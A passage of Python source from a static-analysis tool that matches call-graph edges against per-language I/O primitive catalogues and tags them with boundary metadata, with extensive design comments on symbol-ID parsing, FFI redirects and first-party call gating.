    # AND THE ROW MUST BE THE LONGER SIDE (WI-mujod) unless the hint is a
    # path-derived module: a slot with MORE leading components than the row
    # names a different owner (`mycsvlib.csv` is not `csv`). Equal lengths
    # never reach here -- equal suffixes are equal lists, arm 1.
    #
    # This is EVIDENCE, not the declaration ADR-0051 anticipates: the axiom
    # says the slot names an owner path and that a receiver VARIABLE is the
    # non-conformant notion, and case disagreement is a proxy for that.
    direction_ok = hint_is_path or len(cm_parts) > len(em_parts)
    if direction_ok and cm_parts[-shared:] == em_parts[-shared:] and all(
        c[:1].isupper() == e[:1].isupper()
        # strict=True documents the invariant rather than trusting it:
        # ``shared`` is min(len(cm_parts), len(em_parts)) and both slices
        # are ``[-shared:]``, so the two are the same length by
        # construction. A silent truncation here would make the case test
        # skip components, which is the direction that lets a wrong match
        # back through.
        for c, e in zip(
            cm_parts_raw[-shared:], em_parts_raw[-shared:], strict=True,
        )
    ):
        return True

    # Swift receiver-variable carve-out: single-token names only, catalog ends
    # with hint (never the reverse), and the suffix starts on a word boundary.
    if len(cm_parts) == 1 and len(em_parts) == 1:
        cm, em = cm_parts[0], em_parts[0]
        if len(em) < len(cm) and cm.endswith(em):
            return cm_parts_raw[0][len(cm) - len(em)].isupper()

    return False


#: Dst kinds meaning "this call resolved to a callable DEFINED IN THE ANALYSED REPO".
#:
#: SCOPED NARROWLY ON PURPOSE, and the scope is the load-bearing part.
#: ``variable`` is deliberately absent: a JavaScript ``var dirname = path.dirname``
#: reaches the real ``path.dirname`` through an alias binding where the catalogue tag
#: is CORRECT, and refusing every first-party dst would delete such boundaries.
#: ``attribute`` is absent for the same reason (``os.environ`` and friends reach the
#: pipeline as ``module_attr_ref`` edges).
#:
#: A real tagged boundary carries a dst kind of ``unresolved``, ``attribute``,
#: ``variable`` or ``symbol``, not ``function`` or ``method``, so this gate removes no
#: real boundary. A broader gate is not harmless: running :func:`gate_named_entry` on
#: the hinted path destroys most real boundaries for no gain.
#:
#: Both names are registered ADR-0027 symbol kinds, asserted by
#: ``test_io_boundary_first_party_attribution.py``, so this cannot drift into a private
#: vocabulary.
FIRST_PARTY_CALLABLE_KINDS: frozenset[str] = frozenset({"function", "method"})


def is_first_party_callable_dst(edge_dst: str) -> bool:
    """Did this call resolve to a callable defined inside the analysed repository?

    THE SINGLE ANSWER to that question, consumed by every place that maps an edge onto a
    catalogue entry. The catalogue describes EXTERNAL primitives; a first-party function
    that merely shares a short name with one is a different function, and attributing the
    primitive to it is a false report — of a filesystem write, or (worse) of a subprocess
    launch, the one boundary flagged ``*** HIGH RISK ***`` on the invariant that launching
    an external program is arbitrary code execution. A write-side primitive also
    auto-derives a taint sink (ADR-0017 §2b), so the false attribution propagates into
    claim verdicts rather than staying cosmetic.

    WHY THE KIND SLOT AND NOT THE PATH. A first-party dst reaches the ungated branch
    because :func:`_extract_module_hint` returns ``None`` for a module slot beginning
    ``/`` — its docstring has the right intent ("a file path is not a useful module
    hint") but implements only the ABSOLUTE case, and the CLI resolves the repo root, so
    production always takes it. Tightening that heuristic to catch relative paths too
    would fix the symptom in a way that stays a heuristic: Rust is currently clean ONLY
    because it emits a relative module slot, which is returned as a hint and then fails
    ``_module_matches`` — the right outcome for the wrong reason, and one that would
    evaporate silently if Rust ever emitted absolute paths. The kind slot answers the
    real question directly and is language-agnostic and path-format independent.

    WHAT THIS DOES *NOT* AUTHORISE. A ``True`` here withholds ONLY the ungated
    short-name fallback. It does not skip the edge, because the kind slot does not by
    itself separate first-party from external: a RESOLVED external primitive such as
    ``python:/stdlib/os.py:100-102:os.listdir:function`` — a real stdlib call with a
    file-path module slot and a ``function`` kind — would be wrongly refused if this
    applied at the top of the tagging loop.
    Such an edge still carries its module-qualified NAME, so the exact-qualified match
    identifies it correctly; only a bare, unqualified, hint-less short name is ambiguous,
    and that is the single path this gates.

    Returns ``False`` for any dst that does not carry the five-slot shape. An unprovable
    claim of first-partyness must not suppress a boundary — the safe default here is to
    let the existing gates decide, not to invent a refusal.
    """
    parts = edge_dst.split(":")
    if len(parts) < 5:
        return False
    if parts[-1] not in FIRST_PARTY_CALLABLE_KINDS:
        return False
    # BOTH signals are required, and the second one is not belt-and-braces — the kind
    # slot alone is NOT a first-party marker. Haskell emits its external placeholders as
    # ``haskell:external:0-0:readFile:function``: module slot ``external``, kind
    # ``function``. Keying on kind alone would silently un-tag ``readFile``/``writeFile``
    # there, which is a FALSE NEGATIVE in a security tool — the expensive direction, and
    # exactly what this predicate exists to avoid causing. (That the kind slot carries a
    # different vocabulary across emission paths is INV-kurup's territory, not something
    # to paper over here.) So the module slot must also name a filesystem location, which
    # is what a resolved in-repo symbol carries and what neither a module path (``os``,
    # ``std::fs``) nor the ``external`` placeholder ever does.
    # PATH SLOT VIA THE CHOKEPOINT (INV-divuf) rather than ``parts[1]``, which
    # is a truncation on any colon-bearing path. It would be harmless for the
    # leading-slash test it feeds today, which is exactly why a wrong parse
    # here would go unnoticed.
    return symbol_path_slot(edge_dst).startswith(("/", "\\"))


def short_name_fallback_withheld(
    edge_dst: str, meta: Optional[Mapping[str, Any]],
) -> bool:
    """Is this call BOUND to an in-repo symbol, so no row may claim it by short name?

    THE ROW-CHOICE HALF OF "A BOUND CALL IS NOT A LIBRARY CALL", asked by both
    catalogue consumers (``classify_call_in_catalog`` for io-boundaries, taint's
    ``_match_propagation_entry``; INV-foda). A ``True`` withholds ONLY the gate
    arm of :func:`named_lookup_arm` -- the bare-short-name fallback. A qualified
    name or a module the edge states still decides, exactly as
    :func:`is_first_party_callable_dst` already arranged for a dst that resolved
    to a first-party callable.

    TWO WAYS A CALL IS BOUND, ONE ANSWER:

    * the dst IS a first-party callable (:func:`is_first_party_callable_dst`);
    * the edge is an unresolved stub that a resolved edge to an in-repo symbol
      SUPERSEDED (``meta.superseded_by``, ADR-0057 §14). A survey lists such
      a stub in ``superseded_stubs``, not in ``edges`` (§14.2), so a reader of
      a survey's edges does not meet one. This arm is for edges that have not
      been through that step (a survey of schema 0.29 or older, edges handed
      over before finalize): there the stub sits beside its resolution, and
      its ``external`` slot would send it to the short-name gate as if nothing
      had bound it: a subclass's bare ``readInt()`` that the inherited-calls
      linker resolved to the superclass's own ``readInt`` would classify as
      ``scala.io.StdIn.readInt``, a false ``ipc_recv`` edge (WI-vidof). A bare
      call with NO superseder
      (``import scala.io.StdIn._; readInt()``) is unaffected; ``ambiguous_names``
      could not have told the two apart.

    WHY THE STAMP AND NOT A RE-DERIVATION. ``superseded_by`` is the producer's
    own positive statement, written once by finalize and read here; a second
    same-site match in this module would be the "two homes for one fact" shape
    (INV-foda). Its absence asserts nothing (absent != empty): a stub with
    no superseder is classified normally.
    """
    if is_first_party_callable_dst(edge_dst):
        return True
    return is_superseded_stub(meta)


def _extract_module_hint(edge_dst: str) -> str | None:
    """Extract the module hint from an edge destination symbol ID.

    For unresolved edges with format ``{lang}:{module_hint}:0-0:{name}:unresolved``,
    returns the module_hint part — which is the PATH slot, so it is read through
    :func:`ir.symbol_path_slot` rather than parsed here (INV-fokik).

    NOT ``parts[1]``, which is wrong whenever the path slot carries colons — which
    ADR-0036 Ruling 1 explicitly permits, and which every one of Rust's catalogued
    ``::`` sink modules does. ``rust:std::env:0-0:var:...`` would yield ``std``;
    ``_module_matches("std::env", "std")`` is False; and ``_lookup_named_entry``
    treats a present-but-MISMATCHED module as a REJECTION rather than a degrade, so
    the finding would be dropped in silence. A private parse here would be one more
    home for the slot grammar (WI-ribuz).

    For resolved edges (file paths in position 2), returns None since the
    path is not a useful module hint.
    """
    candidate = symbol_path_slot(edge_dst)
    if not candidate:
        return None
    # Heuristic: file paths start with / or contain .py/.java/.go etc.
    # Module hints are identifiers like "external", "net.Conn", "os"
    if candidate.startswith("/") or candidate.startswith("\\"):
        return None
    return candidate


def _extract_callee_name(edge_dst: str) -> str:
    """Extract a callable name from an edge destination symbol ID.

    Symbol IDs have the format ``language:path:span:name:kind``.  The *name*
    field may itself contain colons (e.g., Objective-C selectors like
    ``removeItemAtPath:error:``).

    Delegates to :func:`ir.symbol_name_slot` (INV-fokik). "Split off kind from the
    right, then take everything after the first three fields" handles a
    colon-bearing NAME but assumes a colon-free PATH, while ADR-0036 Ruling 1 makes
    the path the one colon-TOLERANT slot: on
    ``rust:std::fs:0-0:write:external_symbol`` it would return ``fs:0-0:write``, and
    every Rust colon-bearing sink module would silently miss its catalogue row.
    """
    name = symbol_name_slot(edge_dst)
    if name:
        return name
    # Fewer than five fields — return the last segment (handles minimal IDs
    # like "a:b").
    return edge_dst.rsplit(":", 1)[0] if ":" in edge_dst else edge_dst


def _resolve_ffi_catalog(
    lang: str,
    module_hint: str | None,
    catalogs: Mapping[str, "IoBoundaryCatalog"],
) -> tuple["IoBoundaryCatalog | None", str | None]:
    """Redirect FFI pseudo-namespace lookups to the actual target catalog.

    Go's cgo pseudo-package ``C`` produces edges like
    ``go:C:0-0:fopen:unresolved`` when calling C stdlib functions.  The
    ``go`` catalog contains Go-native IO (``os.Open``, ``net.Listen``),
    not C stdlib entries.  This function detects the ``go:C:`` prefix
    and redirects to the ``c`` catalog, dropping the module hint because
    ``"C"`` is Go's import alias, not a C header/module name.

    Python's pyffi linker uses ``python:C_stdlib:0-0:<name>:unresolved``
    for calls through ``ctypes.CDLL(None)`` or ``ffi.dlopen(None)``.
    Same redirect: the ``python`` catalog has Python-native IO, but these
    calls target C stdlib functions.

    Returns:
        (catalog, adjusted_module_hint) — the catalog to use for lookup
        and the module hint (``None`` when the pseudo-namespace module
        is not a real module in the target language).
    """
    # Go cgo → C stdlib: go:C:0-0:<name>:unresolved
    if lang == "go" and module_hint == "C":
        return catalogs.get("c"), None

    # Python ctypes.CDLL(None) / ffi.dlopen(None) → C stdlib
    if lang == "python" and module_hint == "C_stdlib":
        return catalogs.get("c"), None

    # Ruby FFI gem attach_function → C stdlib/external lib
    if lang == "ruby" and module_hint == "C_ffi":
        return catalogs.get("c"), None

    return catalogs.get(lang), module_hint


def catalog_for_call(
    catalogs: Mapping[str, "IoBoundaryCatalog"],
    dst: str,
    dst_ref: Optional[ExternalRef] = None,
) -> tuple["IoBoundaryCatalog | None", Optional[str]]:
    """``(catalog, module_hint)``: THE ONE ANSWER to "which catalogue speaks for this call".

    The CALLEE's language -- the language slot of the call's dst -- redirected
    through :func:`_resolve_ffi_catalog`, so a cgo call into ``go:C:...`` is
    answered by the C catalogue with no module hint (``C`` is Go's import
    alias, not a C header). The module hint is the structured ``dst_ref``'s
    when the edge carries one (WI-tihup), else the dst id's path slot.

    Every consumer that asks a catalogue about a call asks this first: the
    tagger (:func:`classify_call_in_catalog`), the ``external_potential``
    bucket (:func:`_compute_external_potential`) and verify-claims'
    starvation proxy (``method_starved_modules``). Keyed on the CALLER's
    language instead, a python function calling into a C library would be
    judged by the python catalogue -- which enumerates ``os`` -- and the
    call would vanish from io-boundaries while verify-claims, keyed on the
    callee, still reported it (WI-tobit).
    """
    lang = dst.split(":", 1)[0]
    module_hint = (
        dst_ref.module_path if dst_ref is not None
        else _extract_module_hint(dst)
    )
    return _resolve_ffi_catalog(lang, module_hint, catalogs)


def classify_call(
    catalogs: dict[str, IoBoundaryCatalog],
    dst: str,
    meta: Optional[dict[str, Any]] = None,
    *,
    dst_ref: Optional[ExternalRef] = None,
) -> Optional[IoPrimitive]:
    """The I/O primitive this call reaches, or ``None`` if the catalogue has none.

    THE ONE ANSWER TO "DID THE CATALOGUE CLASSIFY THIS CALL", consumed by
    :func:`tag_io_boundaries` (which stamps the result onto the edge) and by
    ``verify_claims._adjudicate_external_modules`` (which treats a classified
    call as EXAMINED). If those two disagreed, the disagreement would be a false
    safety claim in both directions at once.

    WHY THE COVERAGE GATE NEEDS THIS AND NOT A MODULE-LEVEL TEST. The gate asks
    whether "no chains found" is an examined negative. Asked per MODULE — is this
    module's I/O surface enumerated — the answer is wrong at both ends: it calls
    ``os`` unexamined while the same run classifies ``os.mkdir`` through it, so a
    fixture calling ``json.dump(obj, fh)`` would print *"calls into 2 module(s)
    with no I/O catalog coverage (builtins, json)"* directly above *"2 fs_write
    chain(s) found"* — chains found through those very modules. **A call the catalogue matched was
    examined; that is what examination IS.** The enumeration record is what
    settles the calls it did NOT match, which is a strictly smaller question.

    THE TWO CALLERS DIFFER ONLY IN WHAT THEY CAN SUPPLY, not in the rule. The
    tagger holds real ``Edge`` objects and passes ``dst_ref`` (the WI-tihup
    structured target) straight through; the gate holds serialized dicts and
    passes whatever ``dst_ref`` the map carried, falling back to the
    ``_extract_callee_name`` / ``_extract_module_hint`` pair.
    ``call_construct``, ``io_mode``, the FFI
    pseudo-namespace redirect and the INV-sapit short-name withholding are
    shared verbatim, so a change to any of them moves both consumers together.
    """
    return classify_call_in_catalog(catalogs, dst, meta, dst_ref=dst_ref)[0]


#: Module-slot values meaning "no module identity was recovered".
#:
#: THE CANONICAL HOME. ``taint`` imports this rather than keeping its own copy —
#: the two both filter a module hint before comparing it against a catalogue row,
#: and a set that drifted between them would make one consumer treat a sentinel as
#: a real module name while the other degraded, which is the "one fact, two homes"
#: shape (INV-fokik, INV-zimud).
#:
#: DELIBERATELY NOT WIDENED HERE. Two further values look like non-identities.
#: ``<unknown>`` (minted by ``_parse_dangling_id`` for malformed ids) is inert:
#: no catalogue rows a primitive it could match. Bash's ``redirect`` (name slot
#: ``>``) is NOT a placeholder and must never join this set:
#: ``io_primitives/bash.yaml`` keys its redirection rows on ``module:
#: redirect``, and those rows are how a ``>`` write classifies as ``fs_write``;
#: the module-key axis files it under ``namespace`` (WI-daruz).
_UNRESOLVED_MODULE_PLACEHOLDERS_IO: Final[frozenset[str]] = frozenset(
    {"external", "<external>"}
)


def strip_redundant_module_qualifier(
    module_hint: Optional[str], callee: Optional[str],
) -> Optional[str]:
    """Return ``callee`` without a leading qualifier the module slot ALREADY carries.

    Several analyzers write the module qualifier into BOTH slots (INV-januj;
    INV-fofoj, java half) — java emits ``module_path="System"`` with
    ``name="System.in"``, python ``module_path="sys"`` with ``name="sys.stderr"``
    — while every catalogue keys the name WITHOUT it (``java.lang.System`` + ``in``,
    ``sys`` + ``stderr``). The composed key doubles the prefix and matches nothing.

    Returns ``None`` when nothing is redundant, which is the common case and the
    caller's cue to change nothing.

    THE HEAD IS COMPARED COMPONENT-WISE AGAINST THE HINT'S TAIL, not for equality,
    because the two slots are routinely written at different depths: java's edge
    says ``System`` where the row says ``java.lang.System``. A bare equality test
    would catch python and miss java.

    REDUNDANT IS NOT THE SAME AS QUALIFIED, and only the first is stripped. The
    module slot must already carry the qualifier for it to be dropped: an
    ``os``-hinted ``sys.stderr`` keeps its head, because there the head is
    information rather than repetition.
    """
    if not module_hint or not callee:
        return None
    if module_hint in _UNRESOLVED_MODULE_PLACEHOLDERS_IO:
        return None
    norm_callee = normalize_module_separators(callee)
    head, sep, tail = norm_callee.rpartition(".")
    if not sep or not head or not tail:
        return None
    hint_parts = normalize_module_separators(module_hint).split(".")
    # ``head`` is non-empty by the guard above, so ``split`` yields at least one
    # component and an emptiness check here would be dead.
    head_parts = head.split(".")
    if len(head_parts) > len(hint_parts):
        return None
    if [p.casefold() for p in hint_parts[-len(head_parts):]] != [
        p.casefold() for p in head_parts
    ]:
        return None
    return tail


def classify_call_in_catalog(
    catalogs: dict[str, IoBoundaryCatalog],
    dst: str,
    meta: Optional[dict[str, Any]] = None,
    *,
    dst_ref: Optional[ExternalRef] = None,
) -> tuple[Optional[IoPrimitive], Optional[IoBoundaryCatalog]]:
    """:func:`classify_call`, plus the CATALOGUE the match came from.

    Exists because a caller that needs to ask the catalogue a SECOND question
    about the same match — "is this primitive simultaneously true of several
    boundaries" (INV-zumin) — would otherwise have to re-derive which catalogue
    the dst belongs to. That derivation is not ``dst.split(":")[0]``: it runs
    through :func:`_resolve_ffi_catalog`, so a cgo call into ``go:C:...`` is
    answered by the **C** catalogue. A second copy would get FFI edges wrong
    and would drift from this one the first time the redirect changed — the
    "second home for one fact" failure.

    :func:`classify_call` is a thin wrapper over this, so the two cannot
    disagree about what was matched.
    """
    callee = dst_ref.name if dst_ref is not None else _extract_callee_name(dst)
    catalog, adjusted_hint = catalog_for_call(catalogs, dst, dst_ref)
    if catalog is None:
        return None, None
    edge_meta = meta or {}
    fallback_allowed = not short_name_fallback_withheld(dst, edge_meta)

    def _lookup(
        name: str, hint: Optional[str] = adjusted_hint, *, fallback: bool = fallback_allowed,
    ) -> Optional[IoPrimitive]:
        return first_site_match(edge_meta, lambda construct: catalog.lookup_with_module(
            name, hint,
            call_construct=construct,
            io_modes=call_site_modes(edge_meta),
            io_target_kinds=call_site_target_kinds(edge_meta),
            argument_counts=call_site_argument_counts(edge_meta),
            allow_short_name_fallback=fallback,
        ))

    # The call is on an in-repo type that does not define the member, and
    # finalize named the type's external ancestors (``owner_ancestry``, whose
    # docstring carries the precedence rules; WI-gabuv). A row keyed on the owner AS
    # WRITTEN is tried first, then each ancestor nearest-first, all without the
    # bare-short-name fallback -- which only then gets its usual turn below. An
    # edge with no stamp skips this step.
    for hint in ancestor_retry_hints(adjusted_hint, edge_meta) if callee else ():
        hit = _lookup(callee, hint, fallback=False)
        if hit is not None:
            return hit, catalog

    hit = _lookup(callee) if callee else None
    if hit is not None:
        return hit, catalog

    # The name slot may re-state the qualifier the module slot already carries
    # (java ``System`` + ``System.in``, python ``sys`` + ``sys.stderr``) while
    # every catalogue keys the name WITHOUT it. Retry once on the unqualified
    # name (INV-januj / INV-fofoj).
    #
    # STRICTLY AFTER THE FIRST MISS, WHICH IS THE WHOLE SAFETY ARGUMENT. No call
    # that matches on the first try can change, so this is recall-only by
    # construction and the direction that needs watching is precision — which
    # is left to the gates the retry still runs through (unrelated names such
    # as ``os.path``, ``urllib.parse`` or ``reflect.String`` still resolve to
    # None). Java's ``System.out`` rows, and its only ipc_recv row, are reached
    # through this seam.
    bare = strip_redundant_module_qualifier(adjusted_hint, callee)
    if bare is None:
        return None, catalog
    return _lookup(bare), catalog


def tag_io_boundaries(
    edges: list[Edge],
    catalogs: dict[str, IoBoundaryCatalog],
    *,
    call_types: frozenset[str] = frozenset({
        "calls", "imports",
        # A CONSTRUCTOR IS A CALL SITE (INV-motos). The coverage gate's
        # ``_CALL_SITE_EDGE_TYPES`` carries ``instantiates`` ("a constructor is
        # a genuine classification opportunity"), so a constructor-shaped
        # catalogued primitive (``subprocess.Popen``,
        # ``tempfile.TemporaryDirectory``) counts as EXAMINED there. Were it
        # untaggable here, "no chains found" would read ``confirmed``:
        # ``subprocess.Popen([...])`` would confirm
        # ``{boundary: subprocess, must_not_exist: true}`` while
        # ``subprocess.run([...])`` violates it, only the edge type differing.
        # The subset property is a parity test
        # (``test_the_gate_never_counts_an_edge_type_the_tagger_cannot_tag``)
        # so a divergence fails rather than shipping a false all-clear.
        "instantiates",
        # Attribute-style IO primitives (os.environ, sys.argv, ...) reach the
        # boundary pipeline through module_attr_ref edges, emitted by the
        # Python analyzer and by the shared tree-sitter helper in
        # ``analyze/base.py`` for the other analyzers (WI-guhok, WI-gapam).
        "module_attr_ref",
        # The IPC family (ipc_event, message_send, websocket_message,
        # message_queue) folds to event_publishes; the canonical name
        # preserves I/O-boundary tracing across async channel boundaries
        # (audit-findings 0002, WI-hahap-farid).
        "event_publishes",
        # FFI edges — trace I/O boundaries across language boundaries
        "wasm_bridge", "wasm_load", "bridge_invokes",
        "cgo_bridge", "ffi_bridge",
        "ipc_calls", "ipc_event",
        # Protocol-call family (WI-vumum-juvil) folds to canonical
        # 'calls' + meta['protocol']; HTTP/gRPC/GraphQL traversals
        # transfer via 'calls'. A gRPC RPC implementation is 'implements' +
        # meta['protocol']='grpc' (audit-findings 0016) — matched by the
        # is_grpc_rpc_implementation predicate at the loop below, not a
        # set member.
    }),
) -> int:
    """Tag edges that reach I/O primitives with boundary metadata.

    For each call-type edge, extracts the callee name from the destination
    symbol ID, looks it up in the appropriate language catalog, and stamps
    ``io_boundary`` and ``io_primitive`` into ``edge.meta`` if matched.

    When the destination belongs to an FFI pseudo-namespace (e.g.,
    ``go:C:0-0:fopen:unresolved`` for cgo calls), the lookup is
    redirected to the actual target-language catalog (``c`` in this case)
    so C stdlib IO primitives are recognized even when the cgo linker
    could not resolve the call to a repo-local C symbol.

    Args:
        edges: List of Edge objects to scan (mutated in place).
        catalogs: Language → IoBoundaryCatalog mapping.
        call_types: Edge types to consider. Default includes calls,
            imports, and FFI edge types (wasm_bridge, ipc_calls, etc.)
            so boundary tracing crosses language boundaries. An ``imports``
            edge is tagged only by an ATTRIBUTE row (INV-lagir).

    Returns:
        Number of edges tagged.
    """
    tagged = 0
    for edge in edges:
        if edge.edge_type not in call_types and not is_grpc_rpc_implementation(
            edge.edge_type, edge.meta
        ):
            continue

        # Prefer the structured ExternalRef when present (WI-tihup).
        # ``getattr`` keeps MockEdge-style test doubles without the
        # attribute working.
        #
        # THE LOOKUP ITSELF LIVES IN :func:`classify_call`, not here, because
        # the coverage gate in ``verify_claims`` decides the same question —
        # "did the catalogue classify this call" — and must get the same
        # answer; an approximation there would report calls this loop tags as
        # never examined. One question, one function.
        match, matched_catalog = classify_call_in_catalog(
            catalogs, edge.dst, getattr(edge, "meta", None),
            dst_ref=getattr(edge, "dst_ref", None),
        )
        if match is None or matched_catalog is None:
            continue

        # AN IMPORT IS NOT A CALL (INV-lagir). A Python import's dst is the
        # imported NAME, so ``import glob`` (``python:glob:0-0:glob``) has the
        # (module, name) of the FUNCTION row ``glob.glob`` and would match it:
        # a file whose only content is ``import glob`` would fail a
        # ``must_not_exist`` fs_read claim. ``imports``
        # stays in ``call_types`` for ATTRIBUTE rows only: after ``from os
        # import environ`` the use ``environ["K"]`` emits no edge, so the
        # import is the only thing that makes the read visible. A function or
        # method row has a call site of its own, which carries its chain.
        if edge.edge_type == "imports" and not read_not_called(match.kind):
            continue

        # A call site whose TARGET discards crosses no boundary (INV-nular).
        # `redirect.>` is ONE catalogue row and the target is a per-call-site
        # fact, so the catalogue cannot say this and the analyzer's
        # `io_target_kind` stamp has to.
        #
        # HERE AND NOT IN ``classify_call_in_catalog``, and the difference is
        # not tidiness. The gate and this loop ask DIFFERENT questions of the
        # same match: the gate asks "did the catalogue EXAMINE this call", and
        # the answer is emphatically yes (we know exactly what `> /dev/null`
        # is, which is why we can say it crosses nothing); this loop asks
        # "does the call cross a boundary", and the answer is no. Refusing the
        # match upstream would answer both with "no" and turn the false
        # `violated` into an `inconclusive` — "calls into 1 module(s) that the
        # I/O catalog could not classify (redirect)" — trading a wrong finding
        # for a withheld verdict (the INV-tabaf family) instead of the correct
        # `confirmed` this placement gives.
        if target_kinds_cross_no_boundary(
            call_site_target_kinds(getattr(edge, "meta", None)),
        ):
            continue

        if edge.meta is None:
            edge.meta = {}
        # ``io_boundaries`` (the list) exists because several facts about one
        # call can be true at once (INV-zumin / INV-virat), and a single slot
        # resolved by last-writer-wins silently loses all but one. TWO writers
        # can collide here:
        #
        #  * two CATALOGUE rows declared simultaneously true (INV-zumin —
        #    scala ``Process.apply`` is fs_write AND subprocess);
        #  * a PRODUCER stamp and a catalogue row (INV-virat — an analyzer
        #    stamped ``command_launch`` meaning "control leaves this process",
        #    and a row also describes the call, the way ``curl -> net_send``
        #    is right about the send and silent about the launch).
        #
        # The producer case keeps its stamp as the PRIMARY ``io_boundary``:
        # the analyzer SAW the launch, the catalogue merely ASSERTS the I/O,
        # and the opacity gate (INV-larol) keys on the stamp, so the stamp
        # must survive on this edge rather than on some other copy of it
        # that the gate happens to read. The gate's read order stays as a
        # second line of defence.
        #
        # ``io_boundaries`` stays ADDITIVE either way: absent for the
        # single-fact majority of edges, so a consumer that never learns the
        # key is unaffected.
        simultaneous = matched_catalog.simultaneous_boundaries_for(
            match.qualified_name,
        )
        # The three writes route through the chokepoint (INV-hazov), so
        # the "producer wins / catalogue refines / boundaries union" rules
        # live on the KEYS (axis_meta_keys.META_KEYS) rather than in this
        # branch: keeping a producer stamp is just what ``io_boundary``'s
        # producer_primary declaration MEANS, so there is no second place to
        # forget it.
        existing = edge.meta.get("io_boundary")
        producer_stamp = (
            existing
            if isinstance(existing, str) and existing in PRODUCER_OPAQUE_BOUNDARIES
            else None
        )

        write_meta_key(edge.meta, "io_boundary", match.boundary)
        write_meta_key(edge.meta, "io_primitive", match.qualified_name)
        # Whether hypergumbo vouches for the row is part of the detection's
        # answer (WI-tobit): verify-claims counts this same call as
        # unexamined. Absent for a vouched row, so the majority pays nothing;
        # a re-tag by a vouched row drops a stale stamp.
        if match.unvouched:
            write_meta_key(edge.meta, "io_unvouched", True)
        else:
            edge.meta.pop("io_unvouched", None)

        # ``io_boundaries`` stays ADDITIVE: written only when more than one
        # fact is true, so it is absent for the single-fact majority of edges
        # and a consumer that never learns the key is unaffected.
        # (This is why the call is conditional rather than
        # unconditional-with-an-empty-list.)
        extra = set(simultaneous)
        # A collapsed edge whose call sites span BOTH fs boundaries reports
        # both, rather than trading the write for the read (INV-vukiv).
        extra |= mode_spanned_boundaries(
            matched_catalog, match, call_site_modes(getattr(edge, "meta", None)),
        )
        if producer_stamp is not None:
            extra |= {producer_stamp, match.boundary}
        if extra:
            write_meta_key(edge.meta, "io_boundaries", sorted(extra))
        tagged += 1

    return tagged
